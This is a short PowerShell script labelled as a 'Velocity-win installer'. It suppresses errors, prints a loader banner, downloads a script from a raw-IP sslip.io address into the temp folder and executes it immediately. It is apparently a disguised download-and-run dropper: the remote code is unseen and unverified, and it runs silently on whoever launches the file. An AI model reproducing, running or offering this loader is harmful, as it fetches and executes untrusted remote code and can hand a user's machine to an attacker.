# Velocity-win installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Velocity-win loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Velocity-win.ps1' -OutFile $p
& $p
